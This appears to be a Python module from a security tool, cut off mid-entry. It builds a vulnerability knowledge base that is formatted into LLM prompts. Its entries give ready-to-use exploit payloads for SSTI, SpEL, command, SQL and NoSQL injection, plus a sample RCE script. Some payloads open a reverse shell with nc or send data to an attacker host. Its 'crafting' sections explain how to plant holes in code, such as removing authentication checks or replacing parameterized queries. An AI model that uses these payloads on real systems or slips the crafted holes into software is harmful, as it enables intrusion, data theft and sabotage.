"""Comprehensive vulnerability knowledge base.

This module provides VOS with deep knowledge of vulnerability types:
- How they occur in source code (detection patterns, code examples)
- How to exploit them (exploit techniques, payloads, tools)
- How to craft new vulnerabilities that lead to them (vulnerability crafting)
- How to chain different vulnerabilities together (chaining knowledge)
"""

import logging
from dataclasses import dataclass, field
from enum import Enum
from typing import Any, Optional

logger = logging.getLogger(__name__)


class VulnCategory(Enum):
    """Vulnerability categories organized by attack surface."""
    CODE_EXECUTION = "code_execution"
    INJECTION = "injection"
    DESERIALIZATION = "deserialization"
    FILE_SYSTEM = "file_system"
    NETWORK = "network"
    AUTHENTICATION = "authentication"
    AUTHORIZATION = "authorization"
    CRYPTOGRAPHY = "cryptography"
    MEMORY_CORRUPTION = "memory_corruption"
    CONTAINER_CLOUD = "container_cloud"
    SUPPLY_CHAIN = "supply_chain"
    DATABASE = "database"
    BUSINESS_LOGIC = "business_logic"
    CONFIGURATION = "configuration"
    PRIVILEGE_ESCALATION = "privilege_escalation"
    RACE_CONDITION = "race_condition"
    INFORMATION_DISCLOSURE = "information_disclosure"


@dataclass
class VulnPattern:
    """A detection pattern for identifying a vulnerability in source code."""
    name: str
    description: str
    languages: list[str] = field(default_factory=list)
    # Regex or AST pattern to match
    pattern: str = ""
    # Framework/library specific context
    context: str = ""
    # Example vulnerable code
    vulnerable_example: str = ""
    # Example safe code
    safe_example: str = ""
    # False positive indicators
    false_positives: list[str] = field(default_factory=list)


@dataclass
class ExploitTechnique:
    """How to exploit a vulnerability."""
    name: str
    description: str
    # Payload templates
    payloads: list[str] = field(default_factory=list)
    # Tools commonly used
    tools: list[str] = field(default_factory=list)
    # Prerequisites for exploitation
    prerequisites: list[str] = field(default_factory=list)
    # Post-exploitation impact
    impact: str = ""
    # Difficulty level
    difficulty: str = "medium"  # easy, medium, hard
    # Example exploit code
    exploit_code: str = ""


@dataclass
class CraftingTechnique:
    """How to craft a new vulnerability that can lead to this type."""
    name: str
    description: str
    # What code patterns to introduce
    introduction_patterns: list[str] = field(default_factory=list)
    # What conditions to create
    conditions: list[str] = field(default_factory=list)
    # How to bypass existing protections
    bypass_techniques: list[str] = field(default_factory=list)
    # Example of crafted vulnerable code
    crafted_example: str = ""


@dataclass
class ChainLink:
    """How a vulnerability can be chained with another."""
    target_vuln: str  # ID of the target vulnerability
    chain_type: str  # "enables", "amplifies", "bypasses", "prerequisite"
    description: str
    # What the chain achieves
    chain_impact: str = ""
    # Combined severity
    combined_severity: str = "critical"


@dataclass
class Vulnerability:
    """Complete vulnerability knowledge entry."""
    id: str
    name: str
    category: VulnCategory
    description: str
    severity: str = "high"  # critical, high, medium, low
    cwe: str = ""
    # Detection
    detection_patterns: list[VulnPattern] = field(default_factory=list)
    # Exploitation
    exploit_techniques: list[ExploitTechnique] = field(default_factory=list)
    # Crafting (how to introduce this vulnerability)
    crafting_techniques: list[CraftingTechnique] = field(default_factory=list)
    # Chaining
    chain_links: list[ChainLink] = field(default_factory=list)
    # Tags for search
    tags: list[str] = field(default_factory=list)
    # References
    references: list[str] = field(default_factory=list)

    def to_context_string(self) -> str:
        """Generate a context string for LLM prompts."""
        parts = [f"## {self.name} ({self.id})"]
        parts.append(f"Category: {self.category.value}")
        parts.append(f"Severity: {self.severity}")
        if self.cwe:
            parts.append(f"CWE: {self.cwe}")
        parts.append(f"\n{self.description}")

        if self.detection_patterns:
            parts.append("\n### Detection Patterns:")
            for dp in self.detection_patterns[:3]:
                parts.append(f"- {dp.name}: {dp.description}")
                if dp.vulnerable_example:
                    parts.append(f"  Vulnerable: {dp.vulnerable_example[:200]}")

        if self.exploit_techniques:
            parts.append("\n### Exploit Techniques:")
            for et in self.exploit_techniques[:3]:
                parts.append(f"- {et.name}: {et.description}")
                if et.payloads:
                    parts.append(f"  Payloads: {', '.join(et.payloads[:3])}")

        if self.crafting_techniques:
            parts.append("\n### Crafting (How to introduce this vulnerability):")
            for ct in self.crafting_techniques[:2]:
                parts.append(f"- {ct.name}: {ct.description}")

        if self.chain_links:
            parts.append("\n### Chain Links:")
            for cl in self.chain_links[:3]:
                parts.append(f"- {cl.chain_type} -> {cl.target_vuln}: {cl.description}")

        return "\n".join(parts)


class VulnerabilityKB:
    """Comprehensive vulnerability knowledge base.

    Provides VOS with deep knowledge of:
    - How vulnerabilities occur in source code
    - How to exploit them
    - How to craft new vulnerabilities that lead to them
    - How to chain different vulnerabilities together
    """

    def __init__(self):
        self._vulns: dict[str, Vulnerability] = {}
        self._by_category: dict[VulnCategory, list[str]] = {}
        self._by_tag: dict[str, list[str]] = {}
        self._build_knowledge_base()

    def _build_knowledge_base(self):
        """Build the complete vulnerability knowledge base."""
        self._add_all_vulnerabilities()
        self._build_indexes()

    def _add(self, vuln: Vulnerability):
        """Add a vulnerability to the knowledge base."""
        self._vulns[vuln.id] = vuln
        if vuln.category not in self._by_category:
            self._by_category[vuln.category] = []
        self._by_category[vuln.category].append(vuln.id)
        for tag in vuln.tags:
            if tag not in self._by_tag:
                self._by_tag[tag] = []
            self._by_tag[tag].append(vuln.id)

    def _build_indexes(self):
        """Build lookup indexes."""
        # Index by category
        for cat, ids in self._by_category.items():
            logger.debug(f"Category {cat.value}: {len(ids)} vulnerabilities")

        # Index by tag
        for tag, ids in self._by_tag.items():
            logger.debug(f"Tag '{tag}': {len(ids)} vulnerabilities")

    def get(self, vuln_id: str) -> Optional[Vulnerability]:
        """Get a vulnerability by ID."""
        return self._vulns.get(vuln_id)

    def list_all(self) -> list[Vulnerability]:
        """List all vulnerabilities."""
        return list(self._vulns.values())

    def list_by_category(self, category: VulnCategory) -> list[Vulnerability]:
        """List vulnerabilities by category."""
        ids = self._by_category.get(category, [])
        return [self._vulns[i] for i in ids]

    def search_by_tag(self, tag: str) -> list[Vulnerability]:
        """Search vulnerabilities by tag."""
        ids = self._by_tag.get(tag, [])
        return [self._vulns[i] for i in ids]

    def search(self, query: str) -> list[Vulnerability]:
        """Search vulnerabilities by name, description, or tags."""
        query_lower = query.lower()
        results = []
        for vuln in self._vulns.values():
            if (query_lower in vuln.name.lower() or
                query_lower in vuln.description.lower() or
                any(query_lower in t.lower() for t in vuln.tags)):
                results.append(vuln)
        return results

    def get_chain_partners(self, vuln_id: str) -> list[ChainLink]:
        """Get vulnerabilities that can be chained with this one."""
        vuln = self._vulns.get(vuln_id)
        if not vuln:
            return []
        return vuln.chain_links

    def get_categories(self) -> list[VulnCategory]:
        """Get all vulnerability categories."""
        return list(self._by_category.keys())

    def get_stats(self) -> dict:
        """Get knowledge base statistics."""
        return {
            "total_vulnerabilities": len(self._vulns),
            "categories": len(self._by_category),
            "tags": len(self._by_tag),
            "by_category": {cat.value: len(ids) for cat, ids in self._by_category.items()},
        }

    def get_exploit_context(self, vuln_id: str) -> str:
        """Get exploit-focused context for LLM prompts."""
        vuln = self._vulns.get(vuln_id)
        if not vuln:
            return ""

        parts = [f"## Exploiting: {vuln.name}"]
        parts.append(f"Category: {vuln.category.value}")
        parts.append(f"Severity: {vuln.severity}")

        for et in vuln.exploit_techniques:
            parts.append(f"\n### {et.name}")
            parts.append(et.description)
            if et.payloads:
                parts.append("Payloads:")
                for p in et.payloads[:5]:
                    parts.append(f"  - {p}")
            if et.tools:
                parts.append(f"Tools: {', '.join(et.tools)}")
            if et.prerequisites:
                parts.append(f"Prerequisites: {', '.join(et.prerequisites)}")
            if et.exploit_code:
                parts.append(f"Example exploit:\n{et.exploit_code[:500]}")

        return "\n".join(parts)

    def get_crafting_context(self, vuln_id: str) -> str:
        """Get vulnerability crafting context for LLM prompts."""
        vuln = self._vulns.get(vuln_id)
        if not vuln:
            return ""

        parts = [f"## Crafting: {vuln.name}"]
        parts.append("How to introduce this vulnerability into code:")

        for ct in vuln.crafting_techniques:
            parts.append(f"\n### {ct.name}")
            parts.append(ct.description)
            if ct.introduction_patterns:
                parts.append("Introduction patterns:")
                for p in ct.introduction_patterns:
                    parts.append(f"  - {p}")
            if ct.conditions:
                parts.append("Required conditions:")
                for c in ct.conditions:
                    parts.append(f"  - {c}")
            if ct.bypass_techniques:
                parts.append("Bypass techniques:")
                for b in ct.bypass_techniques:
                    parts.append(f"  - {b}")

        return "\n".join(parts)

    def get_chaining_context(self, vuln_id: str) -> str:
        """Get vulnerability chaining context for LLM prompts."""
        vuln = self._vulns.get(vuln_id)
        if not vuln:
            return ""

        parts = [f"## Chaining: {vuln.name}"]
        parts.append("Vulnerabilities that can be chained with this one:")

        for cl in vuln.chain_links:
            target = self._vulns.get(cl.target_vuln)
            target_name = target.name if target else cl.target_vuln
            parts.append(f"\n### {cl.chain_type.upper()} -> {target_name}")
            parts.append(cl.description)
            if cl.chain_impact:
                parts.append(f"Impact: {cl.chain_impact}")
            parts.append(f"Combined severity: {cl.combined_severity}")

        return "\n".join(parts)

    def get_detection_context(self, vuln_id: str) -> str:
        """Get detection-focused context for LLM prompts."""
        vuln = self._vulns.get(vuln_id)
        if not vuln:
            return ""

        parts = [f"## Detecting: {vuln.name}"]
        parts.append(vuln.description)

        for dp in vuln.detection_patterns:
            parts.append(f"\n### {dp.name}")
            parts.append(dp.description)
            if dp.languages:
                parts.append(f"Languages: {', '.join(dp.languages)}")
            if dp.vulnerable_example:
                parts.append(f"Vulnerable example:\n```{dp.vulnerable_example[:500]}```")
            if dp.safe_example:
                parts.append(f"Safe example:\n```{dp.safe_example[:500]}```")
            if dp.false_positives:
                parts.append(f"False positives: {', '.join(dp.false_positives)}")

        return "\n".join(parts)

    # =========================================================================
    # Knowledge Base Content
    # =========================================================================

    def _add_all_vulnerabilities(self):
        """Add all vulnerability entries to the knowledge base."""
        self._add_code_execution_vulns()
        self._add_injection_vulns()
        self._add_deserialization_vulns()
        self._add_file_system_vulns()
        self._add_network_vulns()
        self._add_auth_vulns()
        self._add_cryptography_vulns()
        self._add_memory_corruption_vulns()
        self._add_container_cloud_vulns()
        self._add_supply_chain_vulns()
        self._add_database_vulns()
        self._add_business_logic_vulns()
        self._add_configuration_vulns()
        self._add_privilege_escalation_vulns()
        self._add_information_disclosure_vulns()

    def _add_code_execution_vulns(self):
        """Add code execution vulnerabilities."""

        # Unauthenticated RCE
        self._add(Vulnerability(
            id="unauth_rce",
            name="Unauthenticated Remote Code Execution",
            category=VulnCategory.CODE_EXECUTION,
            description="Remote code execution without requiring authentication. Enables complete application server compromise.",
            severity="critical",
            cwe="CWE-94",
            tags=["rce", "unauthenticated", "remote", "critical", "pre-auth"],
            detection_patterns=[
                VulnPattern(
                    name="Exposed eval/exec endpoints",
                    description="Endpoints that accept code for execution without authentication",
                    languages=["python", "javascript", "php", "java"],
                    pattern=r"@(app\.route|router\.(get|post)).*\n.*(eval|exec|compile)\s*\(",
                    vulnerable_example="""
@app.route('/api/execute', methods=['POST'])
def execute_code():
    code = request.json.get('code')
    result = eval(code)  # No auth check!
    return jsonify(result=result)
""",
                    safe_example="""
@app.route('/api/execute', methods=['POST'])
@require_auth
def execute_code():
    # Use sandboxed execution
    result = sandboxed_eval(request.json.get('code'))
    return jsonify(result=result)
""",
                ),
            ],
            exploit_techniques=[
                ExploitTechnique(
                    name="Direct code injection via unauthenticated endpoint",
                    description="Send code directly to unauthenticated execution endpoints",
                    payloads=["__import__('os').system('id')", "eval(input)", "exec('import os; os.system(\"id\")')"],
                    tools=["curl", "python", "burp"],
                    prerequisites=["Endpoint discovery", "Identify parameter accepting code"],
                    impact="Complete server compromise - read/write files, execute commands, pivot network",
                    difficulty="easy",
                    exploit_code="""
import requests
# Direct RCE via unauthenticated eval endpoint
payload = {"code": "__import__('os').popen('id').read()"}
r = requests.post('http://target/api/execute', json=payload)
print(r.json())
""",
                ),
            ],
            crafting_techniques=[
                CraftingTechnique(
                    name="Remove authentication from existing RCE endpoint",
                    description="Identify authenticated code execution and remove the auth requirement",
                    introduction_patterns=[
                        "Remove @require_auth decorator",
                        "Remove session validation check",
                        "Add new unauthenticated route that calls existing execution logic",
                    ],
                    conditions=["Code execution functionality exists", "Authentication middleware can be bypassed"],
                    bypass_techniques=["Access via internal network", "Exploit auth bypass to reach endpoint"],
                ),
            ],
            chain_links=[
                ChainLink("ssrf", "enables", "SSRF can reach internal unauthenticated RCE endpoints", "Internal network pivot to RCE"),
                ChainLink("auth_bypass", "prerequisite", "Auth bypass enables access to RCE endpoints", "Full server compromise"),
            ],
        ))

        # Authenticated RCE
        self._add(Vulnerability(
            id="auth_rce",
            name="Authenticated Remote Code Execution",
            category=VulnCategory.CODE_EXECUTION,
            description="Remote code execution requiring authentication. Enables arbitrary server-side command execution.",
            severity="critical",
            cwe="CWE-94",
            tags=["rce", "authenticated", "remote", "critical"],
            detection_patterns=[
                VulnPattern(
                    name="Authenticated code execution endpoints",
                    description="Endpoints accepting code with auth but no sandboxing",
                    languages=["python", "javascript", "php"],
                    pattern=r"@(login_required|require_auth).*\n.*(eval|exec|subprocess\.call)\s*\(",
                    vulnerable_example="""
@app.route('/api/run', methods=['POST'])
@login_required
def run_command():
    cmd = request.json.get('command')
    result = subprocess.run(cmd, shell=True, capture_output=True)
    return result.stdout
""",
                ),
            ],
            exploit_techniques=[
                ExploitTechnique(
                    name="Command injection via authenticated endpoint",
                    description="Inject commands through authenticated execution endpoints",
                    payloads=["; cat /etc/passwd", "| nc attacker 4444 -e /bin/sh", "$(whoami)"],
                    tools=["curl", "sqlmap", "manual"],
                    prerequisites=["Valid credentials", "Identify execution endpoint"],
                    impact="Arbitrary command execution under service account privileges",
                    difficulty="easy",
                ),
            ],
            crafting_techniques=[
                CraftingTechnique(
                    name="Introduce shell=True in subprocess calls",
                    description="Add shell=True to subprocess calls with user-controlled input",
                    introduction_patterns=[
                        "Use subprocess.run(cmd, shell=True) instead of shell=False",
                        "Use os.system() instead of subprocess with list args",
                        "Use eval() on user input",
                    ],
                    conditions=["User input reaches execution function", "No input validation"],
                ),
            ],
            chain_links=[
                ChainLink("auth_bypass", "prerequisite", "Auth bypass enables access to RCE", "Full compromise"),
                ChainLink("ssrf", "enables", "SSRF can reach internal RCE endpoints", "Internal pivot"),
            ],
        ))

        # Template Injection
        self._add(Vulnerability(
            id="ssti",
            name="Server-Side Template Injection",
            category=VulnCategory.INJECTION,
            description="Server-side template injection enables arbitrary backend code execution.",
            severity="critical",
            cwe="CWE-1336",
            tags=["ssti", "template", "injection", "rce", "critical"],
            detection_patterns=[
                VulnPattern(
                    name="User input in template rendering",
                    description="User-controlled input passed directly to template engine",
                    languages=["python", "javascript", "php", "ruby"],
                    pattern=r"(render_template_string|Template|from_string)\s*\(.*request\.",
                    vulnerable_example="""
from flask import Flask, request, render_template_string

@app.route('/greet')
def greet():
    name = request.args.get('name')
    template = f"<h1>Hello {name}</h1>"
    return render_template_string(template)  # SSTI!
""",
                    safe_example="""
from flask import Flask, request, render_template

@app.route('/greet')
def greet():
    name = request.args.get('name')
    return render_template('greet.html', name=name)  # Safe: auto-escaping
""",
                ),
            ],
            exploit_techniques=[
                ExploitTechnique(
                    name="Jinja2 SSTI exploitation",
                    description="Exploit Jinja2 template injection for RCE",
                    payloads=[
                        "{{7*7}}",  # Detection
                        "{{config.__class__.__init__.__globals__['os'].popen('id').read()}}",
                        "{{''.__class__.__mro__[1].__subclasses__()[132].__init__.__globals__['os'].popen('id').read()}}",
                        "{% raw %}{{ self.__init__.__globals__.__builtins__.__import__('os').popen('id').read() }}{% endraw %}",
                    ],
                    tools=["tplmap", "manual", "burp"],
                    prerequisites=["Identify template engine", "Find injection point"],
                    impact="Arbitrary code execution on server",
                    difficulty="medium",
                ),
                ExploitTechnique(
                    name="Twig/Freemarker SSTI",
                    description="Exploit other template engines",
                    payloads=[
                        "{{7*7}}",  # Detection for Twig
                        "{{_self.env.registerUndefinedFilterCallback(\"exec\")}}{{_self.env.getFilter(\"id\")}}",  # Twig RCE
                    ],
                    tools=["tplmap", "manual"],
                    prerequisites=["Identify template engine"],
                    impact="Arbitrary code execution",
                    difficulty="medium",
                ),
            ],
            crafting_techniques=[
                CraftingTechnique(
                    name="Introduce user input into template rendering",
                    description="Pass user-controlled data directly to template engine",
                    introduction_patterns=[
                        "Use render_template_string() with f-string containing user input",
                        "Use Template(user_input).render() instead of safe template",
                        "Build template from user input using string concatenation",
                    ],
                    conditions=["Template engine in use", "User input reaches template context"],
                    bypass_techniques=["Use encoded payloads to bypass filters", "Exploit template engine quirks"],
                ),
            ],
            chain_links=[
                ChainLink("ssrf", "enables", "SSRF can trigger SSTI via internal endpoints", "Internal RCE"),
                ChainLink("xss", "enables", "XSS can deliver SSTI payloads to admin users", "Admin-level RCE"),
            ],
        ))

        # Expression Language Injection
        self._add(Vulnerability(
            id="el_injection",
            name="Expression Language Injection",
            category=VulnCategory.INJECTION,
            description="Expression language injection enables execution of privileged server-side operations.",
            severity="critical",
            cwe="CWE-917",
            tags=["el_injection", "java", "spring", "expression", "critical"],
            detection_patterns=[
                VulnPattern(
                    name="SpEL/OGNL/MVEL injection points",
                    description="User input evaluated as expression language",
                    languages=["java", "kotlin", "scala"],
                    pattern=r"(SpelExpressionParser|ExpressionParser|OgnlUtil|MVEL\.eval).*parseExpression",
                    vulnerable_example="""
@Controller
public class ViewController {
    @GetMapping("/search")
    public String search(@RequestParam("q") String query, Model model) {
        ExpressionParser parser = new SpelExpressionParser();
        Expression expr = parser.parseExpression(query);  // EL Injection!
        model.addAttribute("result", expr.getValue());
        return "results";
    }
}
""",
                ),
            ],
            exploit_techniques=[
                ExploitTechnique(
                    name="Spring SpEL injection",
                    description="Exploit Spring Expression Language for RCE",
                    payloads=[
                        "${T(java.lang.Runtime).getRuntime().exec('id')}",
                        "#{T(java.lang.Runtime).getRuntime().exec(new String[]{'/bin/bash','-c','id'})}",
                    ],
                    tools=["manual", "burp"],
                    prerequisites=["Spring framework identified", "Expression evaluation point found"],
                    impact="Arbitrary command execution",
                    difficulty="medium",
                ),
            ],
            crafting_techniques=[
                CraftingTechnique(
                    name="Introduce SpEL evaluation of user input",
                    description="Add SpEL expression evaluation with user-controlled input",
                    introduction_patterns=[
                        "Use parser.parseExpression(userInput) instead of static expressions",
                        "Pass user input to @Value annotations dynamically",
                        "Use expression-based validation with user input",
                    ],
                    conditions=["Spring framework in use", "Expression parser available"],
                ),
            ],
            chain_links=[
                ChainLink("ssti", "related_to", "Similar template injection pattern", "Combined template attacks"),
            ],
        ))

        # OS Command Injection
        self._add(Vulnerability(
            id="command_injection",
            name="OS Command Injection",
            category=VulnCategory.INJECTION,
            description="OS command injection enables complete underlying server compromise.",
            severity="critical",
            cwe="CWE-78",
            tags=["command_injection", "os", "shell", "rce", "critical"],
            detection_patterns=[
                VulnPattern(
                    name="User input in shell commands",
                    description="User-controlled input passed to shell execution",
                    languages=["python", "javascript", "php", "ruby", "java"],
                    pattern=r"(os\.system|subprocess\.(call|run|Popen).*shell=True|exec|spawn)\s*\(.*request\.",
                    vulnerable_example="""
import subprocess
from flask import request

@app.route('/ping')
def ping():
    host = request.args.get('host')
    result = subprocess.run(f"ping -c 4 {host}", shell=True, capture_output=True)
    return result.stdout
""",
                    safe_example="""
import subprocess
from flask import request
import shlex

@app.route('/ping')
def ping():
    host = request.args.get('host')
    # Validate input
    if not re.match(r'^[a-zA-Z0-9.-]+$', host):
        return "Invalid host", 400
    result = subprocess.run(["ping", "-c", "4", host], capture_output=True)
    return result.stdout
""",
                ),
            ],
            exploit_techniques=[
                ExploitTechnique(
                    name="Shell metacharacter injection",
                    description="Inject shell metacharacters to execute arbitrary commands",
                    payloads=["; id", "| cat /etc/passwd", "`whoami`", "$(id)", "&& nc attacker 4444"],
                    tools=["commix", "manual", "burp"],
                    prerequisites=["Identify injection point", "Determine shell context"],
                    impact="Complete server compromise",
                    difficulty="easy",
                ),
                ExploitTechnique(
                    name="Blind command injection",
                    description="Exploit when output is not directly visible",
                    payloads=["; sleep 10", "; curl http://attacker.com/$(whoami)", "; nslookup $(whoami).attacker.com"],
                    tools=["commix", "manual"],
                    prerequisites=["Time-based or out-of-band detection"],
                    impact="Data exfiltration, reverse shell",
                    difficulty="medium",
                ),
            ],
            crafting_techniques=[
                CraftingTechnique(
                    name="Introduce shell=True with user input",
                    description="Add shell execution with user-controlled input",
                    introduction_patterns=[
                        "Use subprocess.run(cmd, shell=True) with string interpolation",
                        "Use os.system() with f-string containing user input",
                        "Use eval() on user-provided command strings",
                    ],
                    conditions=["Shell execution function available", "User input reaches command string"],
                    bypass_techniques=["Use encoded commands", "Exploit shell parsing quirks", "Use alternative delimiters"],
                ),
            ],
            chain_links=[
                ChainLink("file_read", "enables", "Command injection can read arbitrary files", "Credential theft"),
                ChainLink("ssrf", "enables", "Command injection can make internal requests", "Internal network pivot"),
                ChainLink("priv_esc", "enables", "Command injection runs as service user, may escalate", "Root access"),
            ],
        ))

        # Dynamic Code Evaluation
        self._add(Vulnerability(
            id="dynamic_eval",
            name="Dynamic Code Evaluation",
            category=VulnCategory.CODE_EXECUTION,
            description="Dynamic code evaluation enables arbitrary execution within application processes.",
            severity="critical",
            cwe="CWE-95",
            tags=["eval", "exec", "dynamic", "code_execution", "critical"],
            detection_patterns=[
                VulnPattern(
                    name="eval/exec with user input",
                    description="Dynamic code evaluation functions called with user-controlled input",
                    languages=["python", "javascript", "php"],
                    pattern=r"(eval|exec|Function|setTimeout|setInterval)\s*\(.*request\.|.*input\(|.*params",
                    vulnerable_example="""
@app.route('/calc')
def calculate():
    expr = request.args.get('expr')
    result = eval(expr)  # Dynamic eval!
    return str(result)
""",
                ),
            ],
            exploit_techniques=[
                ExploitTechnique(
                    name="Python eval exploitation",
                    description="Exploit Python eval() for arbitrary code execution",
                    payloads=[
                        "__import__('os').system('id')",
                        "__import__('os').popen('cat /etc/passwd').read()",
                        "[x for x in ().__class__.__base__.__subclasses__() if 'warning' in x.__name__][0]()._module.__builtins__['__import__']('os').system('id')",
                    ],
                    tools=["manual", "burp"],
                    prerequisites=["Identify eval() call", "Determine Python version"],
                    impact="Arbitrary code execution in application process",
                    difficulty="easy",
                ),
            ],
            crafting_techniques=[
                CraftingTechnique(
                    name="Replace safe parsing with eval",
                    description="Replace safe code with eval/exec for 'flexibility'",
                    introduction_patterns=[
                        "Use eval() instead of json.loads() for 'flexible' parsing",
                        "Use exec() to dynamically load modules",
                        "Use eval() for 'dynamic' configuration",
                    ],
                    conditions=["User input can reach eval()"],
                ),
            ],
            chain_links=[
                ChainLink("ssti", "related_to", "Similar dynamic execution pattern", "Combined attacks"),
            ],
        ))

        # Unsafe Reflection
        self._add(Vulnerability(
            id="unsafe_reflection",
            name="Unsafe Reflection",
            category=VulnCategory.CODE_EXECUTION,
            description="Unsafe reflection enables invocation of privileged internal application methods.",
            severity="high",
            cwe="CWE-470",
            tags=["reflection", "java", "php", "dynamic", "high"],
            detection_patterns=[
                VulnPattern(
                    name="Reflection with user input",
                    description="Reflection APIs called with user-controlled class/method names",
                    languages=["java", "php", "csharp"],
                    pattern=r"(Class\.forName|getMethod|invoke|Reflection\.|Class::|new\s+\$).*request\.|.*params",
                    vulnerable_example="""
@Controller
public class ReflectController {
    @PostMapping("/invoke")
    public String invoke(@RequestParam String className,
                        @RequestParam String methodName) throws Exception {
        Class<?> clazz = Class.forName(className);  // Unsafe reflection!
        Object obj = clazz.getDeclaredConstructor().newInstance();
        Method method = clazz.getMethod(methodName);
        return method.invoke(obj).toString();
    }
}
""",
                ),
            ],
            exploit_techniques=[
                ExploitTechnique(
                    name="Java reflection RCE",
                    description="Invoke runtime execution via reflection",
                    payloads=[
                        "className=java.lang.Runtime&methodName=getRuntime",
                        "className=java.lang.ProcessBuilder&methodName=<init>",
                    ],
                    tools=["manual", "ysoserial"],
                    prerequisites=["Reflection endpoint found", "Class name controllable"],
                    impact="Arbitrary method invocation",
                    difficulty="medium",
                ),
            ],
            crafting_techniques=[
                CraftingTechnique(
                    name="Expose reflection endpoints",
                    description="Create endpoints that use reflection with user input",
                    introduction_patterns=[
                        "Add generic 'invoke' endpoint using Class.forName()",
                        "Use reflection for 'dynamic' method dispatch",
                        "Allow user to specify class/method names",
                    ],
                    conditions=["Reflection API available", "User input reaches reflection call"],
                ),
            ],
            chain_links=[],
        ))

        # Insecure Scripting Engines
        self._add(Vulnerability(
            id="scripting_engine",
            name="Insecure Scripting Engines",
            category=VulnCategory.CODE_EXECUTION,
            description="Insecure scripting engines expose privileged execution capabilities to attackers.",
            severity="high",
            cwe="CWE-94",
            tags=["scripting", "nashorn", "graal", "engine", "high"],
            detection_patterns=[
                VulnPattern(
                    name="Script engine with user input",
                    description="Scripting engine evaluating user-controlled code",
                    languages=["java", "javascript"],
                    pattern=r"(ScriptEngine|Nashorn|GraalVM|eval)\s*.*\.(eval|compile)\s*\(.*request",
                ),
            ],
            exploit_techniques=[
                ExploitTechnique(
                    name="Nashorn JavaScript engine escape",
                    description="Escape Nashorn sandbox to access Java classes",
                    payloads=["Java.type('java.lang.Runtime').getRuntime().exec('id')"],
                    tools=["manual"],
                    prerequisites=["Script engine identified", "Java interop available"],
                    impact="Arbitrary Java code execution",
                    difficulty="medium",
                ),
            ],
            crafting_techniques=[],
            chain_links=[],
        ))

    def _add_injection_vulns(self):
        """Add injection vulnerabilities."""

        # SQL Injection
        self._add(Vulnerability(
            id="sql_injection",
            name="SQL Injection",
            category=VulnCategory.INJECTION,
            description="SQL injection enables complete database server compromise.",
            severity="critical",
            cwe="CWE-89",
            tags=["sql", "injection", "database", "critical"],
            detection_patterns=[
                VulnPattern(
                    name="String concatenation in SQL queries",
                    description="SQL queries built with string concatenation or formatting",
                    languages=["python", "javascript", "php", "java", "ruby"],
                    pattern=r"(execute|query)\s*\(.*(%s|\.format|f\"|\+|\.concat)",
                    vulnerable_example="""
@app.route('/users')
def get_users():
    user_id = request.args.get('id')
    query = f"SELECT * FROM users WHERE id = {user_id}"  # SQLi!
    result = db.session.execute(query)
    return jsonify(result.fetchall())
""",
                    safe_example="""
@app.route('/users')
def get_users():
    user_id = request.args.get('id')
    query = "SELECT * FROM users WHERE id = ?"  # Parameterized
    result = db.session.execute(query, (user_id,))
    return jsonify(result.fetchall())
""",
                ),
            ],
            exploit_techniques=[
                ExploitTechnique(
                    name="Union-based SQL injection",
                    description="Extract data using UNION SELECT",
                    payloads=[
                        "' UNION SELECT NULL,NULL--",
                        "' UNION SELECT username,password FROM users--",
                        "1' UNION SELECT table_name,NULL FROM information_schema.tables--",
                    ],
                    tools=["sqlmap", "manual", "burp"],
                    prerequisites=["Identify injection point", "Determine column count"],
                    impact="Complete database extraction",
                    difficulty="easy",
                ),
                ExploitTechnique(
                    name="Blind SQL injection",
                    description="Extract data through boolean/time-based blind injection",
                    payloads=[
                        "' AND SLEEP(5)--",  # Time-based
                        "' AND 1=1--",  # Boolean true
                        "' AND 1=2--",  # Boolean false
                        "' AND ASCII(SUBSTRING((SELECT password FROM users LIMIT 1),1,1))>65--",
                    ],
                    tools=["sqlmap", "manual"],
                    prerequisites=["Time-based or boolean detection"],
                    impact="Database extraction without visible output",
                    difficulty="medium",
                ),
                ExploitTechnique(
                    name="SQL injection to RCE",
                    description="Escalate SQL injection to code execution",
                    payloads=[
                        "'; EXEC xp_cmdshell('whoami')--",  # MSSQL
                        "'; LOAD_FILE('/etc/passwd')--",  # MySQL
                        "'; COPY (SELECT '') TO PROGRAM 'id'--",  # PostgreSQL
                    ],
                    tools=["sqlmap", "manual"],
                    prerequisites=["DBA privileges", "Specific DB config"],
                    impact="Server-level code execution",
                    difficulty="hard",
                ),
            ],
            crafting_techniques=[
                CraftingTechnique(
                    name="Replace parameterized queries with string formatting",
                    description="Introduce SQL injection by using string formatting",
                    introduction_patterns=[
                        "Use f-strings instead of parameterized queries",
                        "Use .format() instead of ? placeholders",
                        "Use string concatenation instead of bind parameters",
                    ],
                    conditions=["Database query exists", "User input reaches query"],
                ),
            ],
            chain_links=[
                ChainLink("file_read", "enables", "SQL injection can read files via LOAD_FILE", "Credential theft"),
                ChainLink("auth_bypass", "enables", "SQL injection can bypass authentication", "Account takeover"),
                ChainLink("rce", "enables", "SQL injection can escalate to RCE via DB features", "Server compromise"),
            ],
        ))

        # NoSQL Injection
        self._add(Vulnerability(
            id="nosql_injection",
            name="NoSQL Injection",
            category=VulnCategory.INJECTION,
            description="NoSQL injection bypasses database authorization and exposes confidential records.",
            severity="high",
            cwe="CWE-943",
            tags=["nosql", "mongodb", "injection", "high"],
            detection_patterns=[
                VulnPattern(
                    name="MongoDB query with user input",
                    description="MongoDB queries built from user input without validation",
                    languages=["javascript", "python"],
                    pattern=r"(find|findOne|aggregate)\s*\(.*request\.|.*req\.(body|query)",
                    vulnerable_example="""
@app.route('/login', methods=['POST'])
def login():
    username = request.json.get('username')
    password = request.json.get('password')
    user = db.users.find_one({"username": username, "password": password})
    if user:
        return "Logged in"
""",
                ),
            ],
            exploit_techniques=[
                ExploitTechnique(
                    name="Authentication bypass via operator injection",
                    description="Bypass authentication using MongoDB operators",
                    payloads=[
                        '{"username": {"$gt": ""}, "password": {"$gt": ""}}',
                        '{"username": {"$ne": null}, "password": {"$ne": null}}',
                        '{"username": {"$regex": "^.*"}, "password": {"$regex": "^.*"}}',
                    ],
                    tools=["manual", "burp"],
                    prerequisites=["JSON input accepted", "MongoDB backend"],
                    impact="Authentication bypass, data extraction",
                    difficulty="easy",
                ),
            ],
            crafting_techniques=[
                CraftingTechnique(
                    name="Pass raw user input to MongoDB queries",
                    description="Allow user input to be interpreted as MongoDB operators",
                    introduction_patterns=[
                        "Use request body directly in find() without type checking",
                        "Allow $operator objects in query parameters",
                    ],
                    conditions=["MongoDB in use", "User input reaches query"],
                ),
            ],
            chain_links=[
                ChainLink("auth_bypass", "enables", "NoSQL injection can bypass auth", "Account takeover"),
            ],
        ))

        # Second-Order Injection
        self._add(Vulnerability(
